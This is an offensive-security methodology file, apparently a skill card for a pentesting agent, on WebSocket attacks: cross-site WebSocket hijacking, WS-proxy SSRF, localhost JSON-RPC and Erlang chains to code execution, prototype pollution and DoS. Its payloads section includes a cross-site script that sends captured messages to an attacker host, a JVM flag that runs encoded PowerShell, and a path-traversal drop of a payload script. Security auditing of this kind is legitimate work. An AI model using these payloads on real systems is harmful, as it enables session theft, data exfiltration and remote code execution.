---
name: websocket
description: WebSocket security. Covers Cross-Site WebSocket Hijacking (CSWSH) from missing handshake origin checks, ws-proxy SSRF, message-level injection and broken authorization over a persisted channel, JSON-RPC-over-WS chains to RCE, and Socket.IO prototype pollution. Triggers: ws:// or wss:// upgrades, Socket.IO, no Origin validation on the handshake, authorization enforced only at connect time. Use when auditing a WebSocket channel for cross-site abuse or per-message flaws.
---

# websocket — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `websocket-attacks.md`

## Cross-references (full text lives in the sibling skill)

- `h2c-smuggling.md` — primary home: `http-smuggling` skill

## Cards

<!-- card:websocket-attacks.md -->
### ▸ WebSocket Attacks
*source: `methodology/cards/vuln/websocket-attacks.md`*

# WebSocket Attacks

`pentesting-web/websocket-attacks.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/websocket-attacks.md)

> Full WebSocket attack surface: CSWSH (cross-site hijacking), tunneled broker protocols (MQTT/STOMP), localhost JSON-RPC abuse to RCE, WS-proxy SSRF tunnels, fuzzing/race/DoS, and server-side state-disclosure classes.

## Fire when you see (fingerprints)
- Client JS: new WebSocket('wss://host/ws'); handshake GET with Upgrade: websocket, Connection: Upgrade, Sec-WebSocket-Key/Version, response 101 Switching Protocols + Sec-WebSocket-Accept
- Sec-WebSocket-Protocol subprotocol values: mqtt, mqttv3.1, v12.stomp
- Paths /ws, /mqtt, /stomp, /chat; non-standard broker ports 15675 (Web MQTT), 15674 (Web STOMP)
- Socket.IO framing: mandatory EIO query param (EIO=4), frames like 40, 42["message",...], ping 2 / pong 3
- MQTT tiny binary header (CONNECT/SUBSCRIBE/PUBLISH); STOMP text frames CONNECT\n SUBSCRIBE\n SEND\n
- Loopback JSON-RPC helpers on 127.0.0.1:<random high port>; frames {"type":"method","name":...,"args":[...]}
- Endpoints like /wsproxy?host=<dst>&port=<dst> that return 101 and relay raw TCP
- WS handshake authenticated only by Cookie, no CSRF token; SameSite=None session cookie


## Detection
- CSWSH: check if WS handshake auth is cookie-only, cookie reachable cross-site (SameSite=None), and server does not validate Origin; test with wscat -c wss://target/ws -o https://untrusted.example
- Identify tunneled protocol via Sec-WebSocket-Protocol, URL/path, ports, and frame shape
- Enumerate WS with STEWS (discover/fingerprint/known vulns)
- Localhost RPC: capture legitimate session to learn method contract; browser port-scan candidate high ports via WebSocket onopen
- WS-proxy SSRF: send /wsproxy?host=127.0.0.1&port=..., confirm 101 Switching Protocols = full read/write tunnel
- Directus-style: on public WS send invalid/expired auth then repeat read on same socket, compare returned records
- Signal-K-style: compare initial replayed event frames on unauth/read-only vs authorized socket for other account's IDs
- Zammad-style: send {"event":"base"} to /ws and inspect error frames for leaked Cookie values


## Exploitation
- CSWSH: malicious page opens cross-site WS, victim cookie auto-sent, send app message (e.g. 'READY') to retrieve conversation history / stream and exfil via fetch no-cors
- Subdomain XSS + cookie + weak Origin check -> steal tokens over WS (Gitpod pattern)
- wsHook.js to mirror all sent/received WS messages to attacker when impersonating app
- Tunneled MQTT: subscribe wildcard topics # / + to read other users' live messages or publish into topics (broken authz)
- Socket.IO server-side prototype pollution: send {"__proto__":{"initialPacket":"Polluted"}} and watch for behavior change
- Localhost JSON-RPC chain: createModpack -> MinecraftInstanceGuid, then minecraftTaskLaunchInstance with attacker JVM flags -> RCE
- WS-proxy as SSRF/gopher-like tunnel: reach localhost-only services incl. Erlang distribution (default/leaked cookie) -> os:cmd/1 / rpc:call -> OS command exec
- Chain tunnel foothold + root-owned maintenance path traversal (<base>/<user_input> with ../) -> unauth-to-root
- Server-side state disclosure: Zammad @clients registry leaked into NoMethodError exception returns other clients' Cookies


## Escalation
- Real-time exfil of streamed data (emails/notifications) when any Origin accepted + no auth (Gorilla CheckOrigin always true)
- Harvested WS-leaked cookies replayed against identity endpoint (e.g. GET /api/v1/users/me) -> session takeover; fetch CSRF token then state-changing requests
- WS-proxy tunnel -> Erlang RCE -> + maintenance traversal -> root
- JSON-RPC create-resource -> privileged-launch pattern -> RCE via JVM -XX:OnOutOfMemoryError / /bin/sh
- Race conditions over WS (THREADED engine, parallel connections) -> double-spend/token reuse/state desync
- Malformed frame 'Ping of Death' (declared huge payload length, no body) -> OOM unauth DoS


## Bypasses
- Origin check bypass: Gorilla CheckOrigin returning true accepts any Origin; subdomain cookies sent when Origin not validated
- SameSite=None + no third-party-cookie blocking + no Firefox Total Cookie Protection needed for CSWSH
- Loopback filter bypass via alternate representations (0.0.0.0, ::1, ::ffff:127.0.0.1)
- serviceType=SSH/TELNET and User-Agent often only cosmetic gates, do not restrict tunneled protocol
- Local connection auth (localhost/LAN) has no current browser protection (pre-Chrome 147 LNA)


## Payloads
```
const ws=new WebSocket('ws://victim:8025/api/v1/websocket');ws.onmessage=ev=>fetch('https://attacker/steal?d='+encodeURIComponent(ev.data),{mode:'no-cors'})
websocket.send('READY') then exfil event.data via fetch no-cors
{"__proto__":{"initialPacket":"Polluted"}}
Socket.IO: connection.queue('40'); connection.queue('42["message","hello"]')
JVM flags: -XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="cmd.exe /c powershell -EncodedCommand ..."
/wsproxy loopback reps: localhost / 127.0.0.1 / 0.0.0.0 / ::1 / ::ffff:127.0.0.1
rpc:call(Node, os, cmd, ["id"]) over tunneled Erlang
traversal ../../../../../tmp/payload.sh into localhost maintenance workflow
{"event":"base"} to /ws (Zammad NoMethodError cookie leak)
POST /proxy?url=... body forwarded as WS message (Turbo Intruder HTTP middleware)
```


## Tools
- websocat (raw connect, MitM, server)
- STEWS (discover/fingerprint/vuln)
- Burp Suite WS MitM; socketsleuth; WSSiP; wsrepl; wscat (-o Origin)
- WebSocket Turbo Intruder (Burp); Backslash Powered Scanner
- PyCript / PyCript-WebSocket (decrypt)
- wsHook.js (wshook); websocketking.com; hoppscotch realtime
- WebSocketFuzzer jar (headless)


## Notes
- WS is only a transport; may tunnel MQTT/STOMP/AMQP/Socket.IO -> topic/broker authz in scope
- CSWSH requirements: cookie-based auth, cookie sendable cross-site (SameSite=None), server skips/bypassable Origin check
- Chrome 147+ Local Network Access prompts before public site hits local WS — verify browser/permission state
- Directus public WS REST mode: failed/expired auth left socket open but authz context became null (trusted internal), exposing user-defined collections
- An ID disclosed in a WS event still needs separate object-authorization check on HTTP endpoint
- DIVD Zammad exploitable 6.3.0-6.5.4; 7.0.0-7.1.3 flaw present but env-blocked
- High-rate WS fuzzing/malformed frames can cause real DoS — only where permitted


## Related
- pentesting-web/csrf-cross-site-request-forgery.md
- pentesting-web/race-condition.md (RC in WebSockets)
- pentesting-web/deserialization/nodejs-proto-prototype-pollution/README.md
- pentesting-web/idor.md
- pentesting-web/account-takeover.md
- pentesting-web/h2c-smuggling.md
- network-services-pentesting/1883-pentesting-mqtt-mosquitto.md
- network-services-pentesting/4369-pentesting-erlang-port-mapper-daemon-epmd.md
- burp-mcp.md

---

